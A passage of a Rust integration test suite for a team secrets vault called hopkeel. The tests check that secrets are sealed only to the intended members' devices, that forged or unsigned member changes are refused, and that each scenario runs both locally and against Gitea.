        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, mut marco) = team(&w, &rt);
        let ana = dev("ana-laptop");
        priya
            .vault
            .put_members(&member_of(&ana.ks, &priya.dev.ks))
            .unwrap();
        let g = |who: &Dev, area: &str, level: Level| Grant {
            person: who.ks.person(),
            area: area.into(),
            level,
        };
        priya
            .vault
            .put_access(&[
                g(&marco.dev, "prod/", Level::Editor),
                g(&marco.dev, "staging/", Level::Editor),
                g(&ana, "staging/", Level::Viewer),
            ])
            .unwrap();
        let (id, _) = priya
            .vault
            .put_secret(SecretString::from("pw"), &to_me(&priya))
            .unwrap();
        priya.edit("Db", |h| {
            h.env.insert(
                "K".into(),
                hopkeel_core::model::EnvValue::Sealed { sealed: id },
            );
        });
        signed_change(
            &priya,
            ".hopkeel/rules.toml",
            b"admin_only_secrets = true\n",
            "vault: rules (v1)",
        );
        assert!(priya.send().pushed > 0);
        let _ = marco.sync();
        let db = marco.host("Db");
        let from = marco
            .vault
            .hosts()
            .find(|(_, h)| h.id == db.id)
            .map(|(f, _)| f.clone())
            .unwrap();
        let old_rel = format!("hosts/{}/{}.toml", from.segments().join("/"), db.slug);
        let bytes = std::fs::read(marco.root.join(&old_rel)).unwrap();
        let mut me = marco
            .vault
            .policy()
            .member(marco.dev.ks.person())
            .unwrap()
            .clone();
        me.devices[0].name = "marco-renamed".into();
        let me_rel = format!(".hopkeel/members/{}.toml", me.slug);
        signed_files(
            &marco,
            &[
                (&old_rel, None),
                (&format!("hosts/staging/{}.toml", db.slug), Some(bytes)),
                (&me_rel, Some(me.to_toml().unwrap().into_bytes())),
            ],
            "move db, rename device",
        );
        // Sent as is (Marco's own app would refuse to re-seal it).
        assert_eq!(
            marco
                .remote
                .push(marco.vault.store().unwrap(), &marco.head(), None)
                .unwrap(),
            PushOutcome::Pushed
        );
        let o = priya.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        assert!(o.resealed.is_empty(), "{o:?}");
        let blob = std::fs::read(priya.root.join(format!("secrets/{id}.age"))).unwrap();
        assert!(hopkeel_core::crypto::secrets::open(&blob, ana.ks.device_identity()).is_err());
        // Re-review N4: Marco then adds a device. Priya's pass shares the value with it (only the
        // changed member key moves), still not with Ana.
        let phone = dev("marco-phone");
        let pd = hopkeel_core::pairing::PairDevice {
            id: phone.ks.device(),
            name: phone.ks.device_name().to_owned(),
            os: "linux".into(),
            age: phone.ks.age_recipient().to_string(),
            ssh: phone.ks.public_key().to_openssh().unwrap(),
        };
        let _ = marco.sync();
        marco.vault.add_own_device(&pd, &|_, _| {}).unwrap();
        assert!(marco.sync().pushed > 0);
        let o = priya.sync();
        assert_eq!(o.resealed.len(), 1, "{o:?}");
        let blob = std::fs::read(priya.root.join(format!("secrets/{id}.age"))).unwrap();
        assert!(hopkeel_core::crypto::secrets::open(&blob, phone.ks.device_identity()).is_ok());
        assert!(
            hopkeel_core::crypto::secrets::open(&blob, ana.ks.device_identity()).is_err(),
            "{o:?}"
        );
        // Round 2 I-2: the narrowing holds in later rounds. Marco adds a tablet: it gets the
        // value, Ana still doesn't.
        let pair = |d: &Dev| hopkeel_core::pairing::PairDevice {
            id: d.ks.device(),
            name: d.ks.device_name().to_owned(),
            os: "linux".into(),
            age: d.ks.age_recipient().to_string(),
            ssh: d.ks.public_key().to_openssh().unwrap(),
        };
        let tablet = dev("marco-tablet");
        marco
            .vault
            .add_own_device(&pair(&tablet), &|_, _| {})
            .unwrap();
        assert!(marco.sync().pushed > 0);
        let _ = priya.sync();
        let blob = std::fs::read(priya.root.join(format!("secrets/{id}.age"))).unwrap();
        let opens = |who: &Dev| {
            hopkeel_core::crypto::secrets::open(&blob, who.ks.device_identity()).is_ok()
        };
        assert!(opens(&tablet));
        assert!(!opens(&ana), "the tablet round widened Db to Ana");
        // Ana (who reads staging/ by the policy, but was never sealed to) pairs a device: it
        // doesn't get Db either.
        let ana_phone = dev("ana-phone");
        let mut ana_m = priya
            .vault
            .policy()
            .member(ana.ks.person())
            .unwrap()
            .clone();
        ana_m.devices.push(hopkeel_core::policy::Device {
            id: ana_phone.ks.device(),
            name: "ana-phone".into(),
            age: ana_phone.ks.age_recipient().to_string(),
            ssh: ana_phone.ks.public_key().to_openssh().unwrap(),
            added: 2,
            added_by: Some(ana.ks.device()),
        });
        // Signed by Ana's own device, as her pairing would be (made in Marco's clone).
        let _ = marco.sync();
        signed_files_as(
            &marco.root,
            marco.vault.id(),
            &ana,
            &[(
                &format!(".hopkeel/members/{}.toml", ana_m.slug),
                Some(ana_m.to_toml().unwrap().into_bytes()),
            )],
            "device: add ana-phone",
        );
        assert_eq!(
            marco
                .remote
                .push(marco.vault.store().unwrap(), &marco.head(), None)
                .unwrap(),
            PushOutcome::Pushed
        );
        let o = priya.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        let blob = std::fs::read(priya.root.join(format!("secrets/{id}.age"))).unwrap();
        assert!(
            hopkeel_core::crypto::secrets::open(&blob, ana_phone.ks.device_identity()).is_err(),
            "{o:?}"
        );
        assert!(hopkeel_core::crypto::secrets::open(&blob, ana.ks.device_identity()).is_err());
    }

    /// Round 2 hardening: the walk-back skips only an admin's automatic re-seal. A member's change
    /// that merely carries that summary (a v1-era re-seal of Db to Ana, which peers took) is still
    /// where the value was written: Priya's next pass keeps it as sealed, Ana keeps reading it.
    pub fn a_members_change_with_the_auto_share_summary_is_not_skipped(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, mut marco) = team(&w, &rt);
        let ana = dev("ana-laptop");
        priya
            .vault
            .put_members(&member_of(&ana.ks, &priya.dev.ks))
            .unwrap();
        let g = |who: &Dev, area: &str, level: Level| Grant {
            person: who.ks.person(),
            area: area.into(),
            level,
        };
        priya
            .vault
            .put_access(&[
                g(&marco.dev, "prod/", Level::Editor),
                g(&marco.dev, "staging/", Level::Editor),
                g(&ana, "staging/", Level::Viewer),
            ])
            .unwrap();
        let (id, _) = priya
            .vault
            .put_secret(SecretString::from("pw"), &to_me(&priya))
            .unwrap();
        priya.edit("Db", |h| {
            h.env.insert(
                "K".into(),
                hopkeel_core::model::EnvValue::Sealed { sealed: id },
            );
        });
        signed_change(
            &priya,
            ".hopkeel/rules.toml",
            b"admin_only_secrets = true\n",
            "vault: rules (v1)",
        );
        assert!(priya.send().pushed > 0);
        let _ = marco.sync();
        // Marco moves Db to staging/ and, under v1, re-seals its value to Ana as well, signing
        // the change with the automatic re-seal's summary.
        let db = marco.host("Db");
        let from = marco
            .vault
            .hosts()
            .find(|(_, h)| h.id == db.id)
            .map(|(f, _)| f.clone())
            .unwrap();
        let old_rel = format!("hosts/{}/{}.toml", from.segments().join("/"), db.slug);
        let bytes = std::fs::read(marco.root.join(&old_rel)).unwrap();
        let to = [
            priya.dev.ks.device_recipient(),
            priya.dev.ks.recovery_recipient(),
            marco.dev.ks.device_recipient(),
            marco.dev.ks.recovery_recipient(),
            ana.ks.device_recipient(),
            ana.ks.recovery_recipient(),
        ];
        let blob =
            hopkeel_core::crypto::secrets::seal(&secrecy::SecretSlice::from(b"pw".to_vec()), &to)
                .unwrap();
        signed_files(
            &marco,
            &[
                (&old_rel, None),
                (&format!("hosts/staging/{}.toml", db.slug), Some(bytes)),
                (&format!("secrets/{id}.age"), Some(blob)),
            ],
            "secrets: share with new devices (1)",
        );
        assert_eq!(
            marco
                .remote
                .push(marco.vault.store().unwrap(), &marco.head(), None)
                .unwrap(),
            PushOutcome::Pushed
        );
        let o = priya.sync();
        assert!(o.unverified.is_empty(), "{o:?}");
        // Marco then adds a device: Priya's pass shares the value with it and keeps Ana.
        let phone = dev("marco-phone");
        let pd = hopkeel_core::pairing::PairDevice {
            id: phone.ks.device(),
            name: phone.ks.device_name().to_owned(),
            os: "linux".into(),
            age: phone.ks.age_recipient().to_string(),
            ssh: phone.ks.public_key().to_openssh().unwrap(),
        };
        let _ = marco.sync();
        marco.vault.add_own_device(&pd, &|_, _| {}).unwrap();
        assert!(marco.sync().pushed > 0);
        let o = priya.sync();
        assert_eq!(o.resealed.len(), 1, "{o:?}");
        let blob = std::fs::read(priya.root.join(format!("secrets/{id}.age"))).unwrap();
        let opens = |who: &Dev| {
            hopkeel_core::crypto::secrets::open(&blob, who.ks.device_identity()).is_ok()
        };
        assert!(opens(&phone));
        assert!(
            opens(&ana),
            "the member's change was skipped as an automatic re-seal"
        );
    }

    /// Test gap: under the rule a member's device re-seals nothing when another member's new
    /// device arrives (only an admin's device does).
    pub fn a_member_device_ignores_another_members_new_device(
        w: Where,
        rt: tokio::runtime::Handle,
    ) {
        let (mut priya, mut marco) = team(&w, &rt);
        priya.vault.put_admin_only_secrets(true).unwrap();
        let readers = [
            priya.dev.ks.device_recipient(),
            marco.dev.ks.device_recipient(),
        ];
        let (id, _) = priya
            .vault
            .put_secret(SecretString::from("pw"), &readers)
            .unwrap();
        priya.edit("Db", |h| {
            h.env.insert(
                "K".into(),
                hopkeel_core::model::EnvValue::Sealed { sealed: id },
            );
        });
        assert!(priya.send().pushed > 0);
        let _ = marco.sync();
        // Priya adds a second device of her own; Marco's round applies it.
        let tablet = dev("priya-tablet");
        let pd = hopkeel_core::pairing::PairDevice {
            id: tablet.ks.device(),
            name: tablet.ks.device_name().to_owned(),
            os: "linux".into(),
            age: tablet.ks.age_recipient().to_string(),
            ssh: tablet.ks.public_key().to_openssh().unwrap(),
        };
        let _ = priya.vault.add_own_device(&pd, &|_, _| {}).unwrap();
        assert!(priya.send().pushed > 0);
        let o = marco.sync();
        assert!(o.resealed.is_empty(), "{o:?}");
        assert_eq!(o.pushed, 0, "{o:?}");
    }

    /// The first-secret confirm names who the secret is sealed for, as the team's verified
    /// policy names them: the admins, plus a host folder's readers ("you" is left out).
    pub fn first_secret_confirm_names_from_teamview(w: Where, rt: tokio::runtime::Handle) {
        let (mut priya, mut marco) = team(&w, &rt);
        let r = outbox::secret_readers(&marco.vault, &marco.trust, &*marco.dev.ks, None).unwrap();
        assert_eq!(r, vec![name_of(&priya)]);
        // Priya, the only admin: just her.
        let r = outbox::secret_readers(&priya.vault, &priya.trust, &*priya.dev.ks, None).unwrap();
        assert!(r.is_empty(), "{r:?}");
        // A secret for a host in prod/ is also sealed to prod's readers.
        let ana = dev("ana-laptop");
        priya
            .vault
            .put_members(&member_of(&ana.ks, &priya.dev.ks))
            .unwrap();
        priya
            .vault
            .put_access(&[
                Grant {
                    person: marco.dev.ks.person(),
                    area: "prod/".into(),
                    level: Level::Editor,
                },
                Grant {
                    person: ana.ks.person(),
                    area: "prod/".into(),
                    level: Level::Viewer,
                },
            ])
            .unwrap();
        assert_eq!(priya.sync().pushed, 2);
        let _ = marco.sync();
        let mut r =
            outbox::secret_readers(&marco.vault, &marco.trust, &*marco.dev.ks, Some("prod/"))
                .unwrap();
        r.sort();
        assert_eq!(r, vec!["ana-laptop".to_owned(), name_of(&priya)]);
    }

    /// A member file accepted only on this device (an outside change no one signed) adds an
    /// admin the team never trusted: the confirm names no one rather than a list that leaves
    /// someone out or names a forged member.
    pub fn forged_manifest_names_no_one_in_confirm(w: Where, rt: tokio::runtime::Handle) {
        let (priya, mut marco) = team(&w, &rt);
        let eve = dev("eve-laptop");
        let mut m = member_of(&eve.ks, &priya.dev.ks);
        m.role = Role::Admin;
        m.name = "Eve".into();
        let rel = format!(".hopkeel/members/{}.toml", eve.ks.person());
        let a = outside_files(&w, &rt, &[(&rel, m.to_toml().unwrap().into_bytes())]);
        let _ = marco.sync();
        accept_here(&mut marco, &a);
        assert!(marco.vault.policy().member(eve.ks.person()).is_some());
        assert_eq!(
            outbox::secret_readers(&marco.vault, &marco.trust, &*marco.dev.ks, None),
            None
        );
    }
}

macro_rules! scenario {
    ($name:ident, $gitea:ident) => {
        #[tokio::test(flavor = "multi_thread")]
        async fn $name() {
            let tmp = tempfile::tempdir().unwrap();
            let w = team::bare(&tmp);
            let rt = tokio::runtime::Handle::current();
            blocking(move || team::$name(w, rt)).await;
            drop(tmp);
        }

        #[tokio::test(flavor = "multi_thread")]
        async fn $gitea() {
            if !enabled() {
                return;
            }
            let _l = GITEA_REPO.lock().await;
            let rt = tokio::runtime::Handle::current();
            blocking(move || team::$name(team::Where::Gitea, rt)).await;
        }
    };
}

scenario!(
    two_members_concurrent_edits_merge_or_conflict,
    two_members_concurrent_edits_merge_or_conflict_on_gitea
);
scenario!(
    a_restored_value_this_device_cannot_open_is_refused_with_why,
    a_restored_value_this_device_cannot_open_is_refused_with_why_on_gitea
);
scenario!(
    the_write_check_judges_by_heads_policy_and_known_devices,
    the_write_check_judges_by_heads_policy_and_known_devices_on_gitea
);
scenario!(
    a_resolve_that_changes_nothing_is_not_refused_by_the_write_check,
    a_resolve_that_changes_nothing_is_not_refused_by_the_write_check_on_gitea
);
scenario!(
    a_resolve_never_restores_a_sealed_value_the_other_side_pointed_at,
    a_resolve_never_restores_a_sealed_value_the_other_side_pointed_at_on_gitea
);
scenario!(
    offline_edits_queue_and_push_later,
    offline_edits_queue_and_push_later_on_gitea
);
scenario!(
    unverified_incoming_is_held_and_own_edits_wait,
    unverified_incoming_is_held_and_own_edits_wait_on_gitea
);
scenario!(
    accept_for_me_then_push_keeps_others_unverified_until_endorse,
    accept_for_me_then_push_keeps_others_unverified_until_endorse_on_gitea
);
scenario!(
    accept_is_local_and_moves_trusted_head,
    accept_is_local_and_moves_trusted_head_on_gitea
);
scenario!(
    endorse_refused_for_viewer_with_reason,
    endorse_refused_for_viewer_with_reason_on_gitea
);
scenario!(
    endorse_commit_passes_peers_verification,
    endorse_commit_passes_peers_verification_on_gitea
);
scenario!(
    endorse_forge_merge_after_its_branch,
    endorse_forge_merge_after_its_branch_on_gitea
);
scenario!(
    oversized_incoming_change_is_listed_unread,
    oversized_incoming_change_is_listed_unread_on_gitea
);
scenario!(
    endorse_refused_for_change_stacked_on_an_only_accepted_parent,
    endorse_refused_for_change_stacked_on_an_only_accepted_parent_on_gitea
);
scenario!(
    endorse_after_accepting_a_grant_is_refused,
    endorse_after_accepting_a_grant_is_refused_on_gitea
);
scenario!(
    endorse_refused_when_access_changed_since,
    endorse_refused_when_access_changed_since_on_gitea
);
scenario!(
    diff_never_contains_secret_values,
    diff_never_contains_secret_values_on_gitea
);
scenario!(
    policy_touching_change_is_security_relevant,
    policy_touching_change_is_security_relevant_on_gitea
);
scenario!(
    summary_groups_by_change_and_counts_security,
    summary_groups_by_change_and_counts_security_on_gitea
);
scenario!(
    unverified_never_summarised,
    unverified_never_summarised_on_gitea
);
scenario!(
    summary_never_contains_secret_values,
    summary_never_contains_secret_values_on_gitea
);
scenario!(
    forged_manifest_is_not_summarised_as_its_claimed_signer,
    forged_manifest_is_not_summarised_as_its_claimed_signer_on_gitea
);
scenario!(
    verified_signer_names_merges_and_endorses,
    verified_signer_names_merges_and_endorses_on_gitea
);
scenario!(
    foreign_anchor_merged_in_names_no_one,
    foreign_anchor_merged_in_names_no_one_on_gitea
);
scenario!(
    vault_id_mismatch_names_no_one,
    vault_id_mismatch_names_no_one_on_gitea
);
scenario!(
    accepted_device_grant_names_no_one,
    accepted_device_grant_names_no_one_on_gitea
);
scenario!(
    single_added_member_file_is_counted,
    single_added_member_file_is_counted_on_gitea
);
scenario!(merge_with_edits_is_said, merge_with_edits_is_said_on_gitea);
scenario!(
    rewritten_remote_history_is_not_applied,
    rewritten_remote_history_is_not_applied_on_gitea
);
scenario!(
    admin_push_my_version_repairs_a_rewritten_remote,
    admin_push_my_version_repairs_a_rewritten_remote_on_gitea
);
scenario!(
    discard_refused_local_changes_keeps_a_recovery_ref,
    discard_refused_local_changes_keeps_a_recovery_ref_on_gitea
);
scenario!(
    incoming_removal_reseals_queued_local_secrets_before_push,
    incoming_removal_reseals_queued_local_secrets_before_push_on_gitea
);
scenario!(
    local_removal_reseals_incoming_secrets_before_push,
    local_removal_reseals_incoming_secrets_before_push_on_gitea
);
scenario!(
    resolve_mine_after_removal_reseals,
    resolve_mine_after_removal_reseals_on_gitea
);
scenario!(
    resolve_theirs_after_removal_makes_no_change,
    resolve_theirs_after_removal_makes_no_change_on_gitea
);
scenario!(
    member_added_then_removed_round_trip,
    member_added_then_removed_round_trip_on_gitea
);
scenario!(
    resolve_writes_choice_and_syncs,
    resolve_writes_choice_and_syncs_on_gitea
);
scenario!(
    newer_format_by_sync_turns_read_only,
    newer_format_by_sync_turns_read_only_on_gitea
);
scenario!(invite_round_trip, invite_round_trip_over_gitea);
scenario!(
    clone_by_non_member_is_read_only,
    clone_by_non_member_is_read_only_on_gitea
);
scenario!(
    badge_only_where_unverified_waits,
    badge_only_where_unverified_waits_on_gitea
);
scenario!(
    tooltip_never_contains_secret_values,
    tooltip_never_contains_secret_values_on_gitea
);
scenario!(
    badge_names_a_member_refused_by_the_team_verifier,
    badge_names_a_member_refused_by_the_team_verifier_on_gitea
);
scenario!(
    badge_names_no_one_for_a_forged_manifest,
    badge_names_no_one_for_a_forged_manifest_on_gitea
);
scenario!(
    badge_survives_a_rollback_merge,
    badge_survives_a_rollback_merge_on_gitea
);
scenario!(
    badge_survives_an_orphan_merge,
    badge_survives_an_orphan_merge_on_gitea
);
scenario!(
    badge_follows_the_trusted_path_not_a_rewritten_id,
    badge_follows_the_trusted_path_not_a_rewritten_id_on_gitea
);
scenario!(
    tooltip_text_is_bounded_and_cleaned,
    tooltip_text_is_bounded_and_cleaned_on_gitea
);
scenario!(
    badge_follows_what_a_host_uses,
    badge_follows_what_a_host_uses_on_gitea
);
scenario!(
    team_policy_names_as_the_team_does,
    team_policy_names_as_the_team_does_on_gitea
);
scenario!(moved_host_reads_moved, moved_host_reads_moved_on_gitea);
scenario!(
    badge_reaches_hosts_through_their_folder,
    badge_reaches_hosts_through_their_folder_on_gitea
);
scenario!(
    moved_in_two_changes_reads_moved_with_its_edit,
    moved_in_two_changes_reads_moved_with_its_edit_on_gitea
);
scenario!(
    padding_never_hides_the_address,
    padding_never_hides_the_address_on_gitea
);
scenario!(
    a_forge_merge_badges_only_its_branch,
    a_forge_merge_badges_only_its_branch_on_gitea
);
scenario!(
    a_hosts_pinned_key_tunnel_and_snippet_badge_it,
    a_hosts_pinned_key_tunnel_and_snippet_badge_it_on_gitea
);
scenario!(
    secret_changes_wait_until_sent_background_sync_skips_them,
    secret_changes_wait_until_sent_background_sync_skips_them_on_gitea
);
scenario!(
    discard_removes_waiting_change,
    discard_removes_waiting_change_on_gitea
);
scenario!(
    a_moved_secret_waits_until_sent_and_another_member_opens_it,
    a_moved_secret_waits_until_sent_and_another_member_opens_it_on_gitea
);
scenario!(
    admin_only_secrets_refused_in_core_for_member,
    admin_only_secrets_refused_in_core_for_member_on_gitea
);
scenario!(
    a_members_value_change_is_refused_by_a_peer,
    a_members_value_change_is_refused_by_a_peer_on_gitea
);
scenario!(
    admins_auto_reseal_never_follows_a_members_reader_move,
    admins_auto_reseal_never_follows_a_members_reader_move_on_gitea
);
scenario!(
    a_members_change_with_the_auto_share_summary_is_not_skipped,
    a_members_change_with_the_auto_share_summary_is_not_skipped_on_gitea
);
scenario!(
    a_member_device_ignores_another_members_new_device,
    a_member_device_ignores_another_members_new_device_on_gitea
);
scenario!(
    a_members_new_device_gets_its_keys_from_an_admin,
    a_members_new_device_gets_its_keys_from_an_admin_on_gitea
);
scenario!(
    a_revoke_list_that_failed_is_written_next_round,
    a_revoke_list_that_failed_is_written_next_round_on_gitea
);
scenario!(
    two_admins_write_one_revoke_list_at_once,
    two_admins_write_one_revoke_list_at_once_on_gitea
);
scenario!(
    a_device_that_never_held_a_key_gets_no_list,
    a_device_that_never_held_a_key_gets_no_list_on_gitea
);
scenario!(
    an_admin_lists_a_members_own_device_revoke,
    an_admin_lists_a_members_own_device_revoke_on_gitea
);
scenario!(
    a_removal_lists_credentials_every_member_sees_until_rotated,
    a_removal_lists_credentials_every_member_sees_until_rotated_on_gitea
);
scenario!(
    first_secret_confirm_names_from_teamview,
    first_secret_confirm_names_from_teamview_on_gitea
);
scenario!(
    forged_manifest_names_no_one_in_confirm,
    forged_manifest_names_no_one_in_confirm_on_gitea
);
scenario!(
    a_reencrypted_waiting_change_still_waits,
    a_reencrypted_waiting_change_still_waits_on_gitea
);
scenario!(
    changing_an_existing_secret_value_waits,
    changing_an_existing_secret_value_waits_on_gitea
);
scenario!(
    a_rewound_remote_lists_nothing_and_discards_nothing,
    a_rewound_remote_lists_nothing_and_discards_nothing_on_gitea
);
scenario!(
    a_revoke_goes_out_without_send,
    a_revoke_goes_out_without_send_on_gitea
);
scenario!(
    a_revoke_is_refused_while_a_change_waits,
    a_revoke_is_refused_while_a_change_waits_on_gitea
);
scenario!(
    the_verifier_refuses_a_members_rules_change,
    the_verifier_refuses_a_members_rules_change_on_gitea
);
scenario!(
    waiting_for_review_still_lists_and_sends_own_changes,
    waiting_for_review_still_lists_and_sends_own_changes_on_gitea
);
scenario!(
    a_hopkeel_change_adding_a_secret_waits,
    a_hopkeel_change_adding_a_secret_waits_on_gitea
);
